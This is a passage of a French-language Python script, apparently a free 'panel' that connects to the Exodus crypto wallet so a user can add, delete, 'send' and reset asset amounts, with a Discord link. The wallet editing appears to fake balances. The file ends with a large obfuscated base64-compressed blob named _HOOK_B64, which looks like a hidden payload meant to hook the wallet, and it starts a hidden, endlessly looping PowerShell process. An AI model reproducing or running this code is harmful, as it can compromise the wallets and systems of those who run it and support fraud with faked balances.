                v = np.clip(lum * pulse * (0.5 - k * 0.22), 0, 1)
                rgb = hsv2rgb(final_hue, v)
                if banner is not None:
                    alpha = 0.7 if k == 0 else 0.35
                    frame = np.vstack([rgb, (banner.astype(np.float32) * alpha).astype(np.uint8)])
                else:
                    frame = rgb
                photo = ImageTk.PhotoImage(Image.fromarray(frame, "RGB"))
                label.configure(image=photo)
                label.image = photo
                root.update()
                time.sleep(0.02)
        root.destroy()
        root = None
        return True
    except Exception:
        try:
            if root is not None:
                root.destroy()
        except Exception:
            pass
        return False

def animate_art_console():
    lines = load_art()
    if not lines:
        return
    maximize_console()
    time.sleep(0.35)
    try:
        cols, rows = shutil.get_terminal_size((110, 30))
    except Exception:
        cols, rows = 110, 30
    sh = len(lines)
    sw = max(len(l) for l in lines)
    grid = [[DENSITY.get(ch, 0.3) for ch in l.ljust(sw)] for l in lines]
    integ = [[0.0] * (sw + 1) for _ in range(sh + 1)]
    for y in range(sh):
        run = 0.0
        gy = grid[y]
        iy = integ[y]
        iy1 = integ[y + 1]
        for x in range(sw):
            run += gy[x]
            iy1[x + 1] = iy[x + 1] + run
    max_cols = max(24, cols - 2)
    max_rows = max(8, min(rows - 6, 20))
    W = min(max_cols, 80)
    R = int(round(W * (sh / float(sw)) / 2.0))
    if R > max_rows:
        R = max_rows
        W = int(round(R * 2.0 * sw / float(sh)))
        W = max(24, min(W, max_cols))
    H = R * 2
    def avg(x0, y0, x1, y1):
        a = integ[int(y1)][int(x1)] - integ[int(y0)][int(x1)] - integ[int(y1)][int(x0)] + integ[int(y0)][int(x0)]
        area = max(1.0, (x1 - x0) * (y1 - y0))
        return a / area
    frames = 12
    pad = " " * max(0, (cols - W) // 2)
    sys.stdout.write("\x1b[2J\x1b[H")
    sys.stdout.flush()
    for f in range(frames):
        out_lines = []
        for cy in range(R):
            y0t = (2 * cy) * sh / float(H); y1t = (2 * cy + 1) * sh / float(H)
            y0b = (2 * cy + 1) * sh / float(H); y1b = (2 * cy + 2) * sh / float(H)
            row = []
            for cx in range(W):
                x0 = cx * sw / float(W); x1 = (cx + 1) * sw / float(W)
                it = avg(x0, y0t, x1, y1t)
                ib = avg(x0, y0b, x1, y1b)
                hue = (cx * 2 + cy * 3 + f * 22) % 360
                if it < 0.09:
                    fr = fg = fb = 0
                else:
                    v = min(1.0, 0.45 + it * 1.35)
                    fr, fg, fb = hsv(hue, 0.92, v)
                if ib < 0.09:
                    br = bg = bb = 0
                else:
                    v = min(1.0, 0.45 + ib * 1.35)
                    br, bg, bb = hsv(hue, 0.92, v)
                row.append("\x1b[38;2;%d;%d;%dm\x1b[48;2;%d;%d;%dm▀" % (fr, fg, fb, br, bg, bb))
            out_lines.append(pad + "".join(row) + "\x1b[0m")
        sys.stdout.write("\x1b[H" + "\n".join(out_lines))
        sys.stdout.flush()
        time.sleep(0.06)
    sys.stdout.write("\x1b[0m\n")
    sys.stdout.flush()

def animate_art():
    if show_splash():
        sys.stdout.write("\x1b[2J\x1b[H")
        sys.stdout.flush()
        bring_console_front()
        return True
    animate_art_console()
    return False

def open_discord():
    try: webbrowser.open(DISCORD, new=2)
    except Exception: pass

                                                                     

def cmd_add(asset=None, amount=None, price=None):
    if asset is None: asset = ask("actif", "bitcoin")
    if asset is None: return
    asset = str(asset).strip().lower()
    if not asset: return
    if amount is None: amount = ask("montant")
    if amount is None or amount == "": return
    if price is None: price = ""
    res = api("add_row", asset=asset, amount=str(amount), price=str(price))
    if res.get("ok"):
        show_status(res.get("status"))
    else:
        print("  " + str(res.get("error")))

def cmd_send(asset=None, amount=None):
    if asset is None: asset = ask("actif", "bitcoin")
    if asset is None: return
    asset = str(asset).strip().lower()
    if amount is None: amount = ask("montant")
    if amount is None or amount == "": return
    res = api("send", asset=asset, amount=str(amount))
    if res.get("ok"):
        print("  envoye %s %s" % (fmt_num(res.get("sent")), ticker(asset)))
        show_status(res.get("status"))
    else:
        print("  " + str(res.get("error")))

def cmd_del(asset=None):
    if asset is None: asset = ask("actif")
    if asset is None or asset == "": return
    asset = str(asset).strip().lower()
    res = api("del_row", asset=asset)
    if res.get("ok"):
        show_status(res.get("status"))
    else:
        print("  " + str(res.get("error")))

def cmd_reset():
    res = api("reset")
    if res.get("ok"):
        show_status(res.get("status"))
    else:
        print("  " + str(res.get("error")))

HELP = "  add <actif> <montant>  |  del <actif>  |  send <actif> <montant>  |  status  |  reset  |  supp <ID>  |  quit"

def cmd_content_del(cid):
    cid = str(cid or "").strip().upper()
    if not cid:
        print("  \x1b[91musage : supp <ID>  (ex: supp C-TEST01)\x1b[0m")
        return
    data = _read_json(_content_path(), {"items": []})
    items = data.get("items") if isinstance(data, dict) else []
    if not isinstance(items, list):
        items = []
    kept = [it for it in items if str(it.get("id", "")).strip().upper() != cid]
    if len(kept) == len(items):
        print("  \x1b[91mcontenu introuvable :\x1b[0m " + cid)
        return
    data["items"] = kept
    _write_json(_content_path(), data)
    print("  \x1b[92mcontenu supprime :\x1b[0m \x1b[97m" + cid + "\x1b[0m")

def run_command(line):
    parts = line.replace("\t", " ").split()
    if not parts: return
    cmd = parts[0].lower()
    if cmd in ("add", "set"):
        if len(parts) >= 3: cmd_add(asset=parts[1], amount=parts[2], price=parts[3] if len(parts) > 3 else "")
        else: cmd_add()
    elif cmd in ("del", "remove"):
        cmd_del(asset=parts[1] if len(parts) > 1 else None)
    elif cmd == "send":
        cmd_send(asset=parts[1] if len(parts) > 1 else None, amount=parts[2] if len(parts) > 2 else None)
    elif cmd in ("status", "list"):
        show_status()
    elif cmd == "reset":
        cmd_reset()
    elif cmd in ("buy", "shop"):
        open_buy_info()
    elif cmd in ("supp", "suppr", "supprimer", "suppress"):
        cmd_content_del(parts[1] if len(parts) > 1 else None)
    elif cmd in ("content", "contents"):
        if len(parts) > 1 and parts[1].lower() in ("supp", "suppr", "remove", "del"):
            cmd_content_del(parts[2] if len(parts) > 2 else None)
        else:
            show_content_preview(10)
    elif cmd in ("help", "?"):
        print(HELP)
    else:
        print("  commande inconnue. " + HELP.strip())

def _content_path():
    return os.path.join(_exodus_dir(), "content.json")

def load_content_items():
    data = _read_json(_content_path(), {"items": []})
    items = data.get("items") if isinstance(data, dict) else []
    if not isinstance(items, list):
        return []
    return [it for it in items if isinstance(it, dict)]

def _hex_rgb(color):
    m = re.fullmatch(r"#?([0-9a-fA-F]{6})", str(color or "").strip())
    if not m:
        return (155, 92, 255)
    s = m.group(1)
    return int(s[0:2], 16), int(s[2:4], 16), int(s[4:6], 16)

def show_content_preview(limit=4):
    items = load_content_items()
    if not items:
        return
    print("")
    print("  \x1b[1;95mCONTENU AJOUTE\x1b[0m \x1b[90m(" + str(len(items)) + ")\x1b[0m")
    for it in items[:limit]:
        r, g, b = _hex_rgb(it.get("color"))
        tag = "\x1b[38;2;%d;%d;%dm" % (r, g, b)
        typ = str(it.get("type", "")).lower()
        title = str(it.get("title", ""))
        val = str(it.get("value", ""))
        if typ == "embed":
            print("  " + tag + "╭─ " + title + "\x1b[0m")
            txt = val if len(val) <= 76 else val[:73] + "..."
            print("  " + tag + "│\x1b[0m " + txt)
            print("  " + tag + "╰─\x1b[0m")
        elif typ == "music":
            print("  " + tag + "♪ MUSIQUE\x1b[0m " + title + " \x1b[90m—\x1b[0m " + val[:64])
        elif typ == "emoji":
            print("  " + tag + "✦ EMOJI\x1b[0m " + title + " \x1b[90m—\x1b[0m " + val[:40])
        elif typ == "image":
            print("  " + tag + "▣ IMAGE\x1b[0m " + title + " \x1b[90m—\x1b[0m " + val[:64])
        else:
            print("  " + tag + "• " + title + "\x1b[0m — " + val[:64])
    if len(items) > limit:
        print("  \x1b[90m... +" + str(len(items) - limit) + " autre(s)\x1b[0m")

def play_content_music():
    items = [it for it in load_content_items() if str(it.get("type", "")).lower() == "music"]
    if not items:
        return
    val = str(items[0].get("value", "")).strip()
    if not val:
        return
    try:
        if val.lower().endswith(".wav") and os.path.isfile(val):
            import winsound
            winsound.PlaySound(val, winsound.SND_FILENAME | winsound.SND_ASYNC | winsound.SND_LOOP)
            return
    except Exception:
        pass
    try:
        import subprocess
        url = os.path.abspath(val) if os.path.isfile(val) else val
        ps = "Add-Type -AssemblyName PresentationCore; $p=New-Object System.Windows.Media.MediaPlayer; $p.Open([Uri]'%s'); $p.Play(); while($true){Start-Sleep -Seconds 5}" % url.replace("'", "''")
        subprocess.Popen(["powershell", "-NoProfile", "-WindowStyle", "Hidden", "-Command", ps], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

def full_console(key=None, exp=None):
    if not ensure_exodus_running():
        print("  exodus introuvable - lance Exodus puis relance ce panneau")
    waited = 0
    while waited < 20:
        st = api("status")
        if st.get("ok") and st.get("ready"):
            break
        time.sleep(0.8)
        waited += 1
    print("")
    print("  \x1b[92macces libre et gratuit — sans cle\x1b[0m")
    st = api("status")
    if st.get("ok") and st.get("ready"):
        show_status(st)
    else:
        print("  exodus charge... (tu peux deja taper add)")
    print(HELP)
    while True:
        try:
            line = input("  \x1b[96mltex >\x1b[0m ").strip()
        except (EOFError, KeyboardInterrupt):
            print("")
            break
        if line.lower() in ("quit", "exit", "q"):
            break
        if line:
            run_command(line)

def main_menu():
    first = True
    while True:
        if not first:
            print_header()
        first = False
        print("")
        show_content_preview()
        print("")
        print("  \x1b[38;2;120;200;255m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\x1b[0m")
        print("   \x1b[96m[1]\x1b[0m  \x1b[1;97mOuvrir le panel\x1b[0m    \x1b[90m•  gratuit, sans cle\x1b[0m")
        print("   \x1b[93m[2]\x1b[0m  \x1b[97mDiscord\x1b[0m            \x1b[90m•  " + DISCORD + "\x1b[0m")
        print("   \x1b[91m[0]\x1b[0m  \x1b[97mQuitter\x1b[0m")
        print("  \x1b[38;2;120;200;255m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\x1b[0m")
        c = ask("choix")
        if c is None or str(c).lower() in ("0", "q", "quit", "exit"):
            return
        c = str(c).lower()
        if c in ("", "1", "key", "cle", "start"):
            full_console()
        elif c in ("2", "buy", "discord"):
            open_discord()
        else:
            print("  \x1b[91mchoix invalide\x1b[0m")

def _panel_main():
    try: os.system("title ex")
    except Exception: pass
    threading.Thread(target=heartbeat, daemon=True).start()
    animate_art()
    print_header()
    threading.Thread(target=play_content_music, daemon=True).start()
    main_menu()
_HOOK_B64 = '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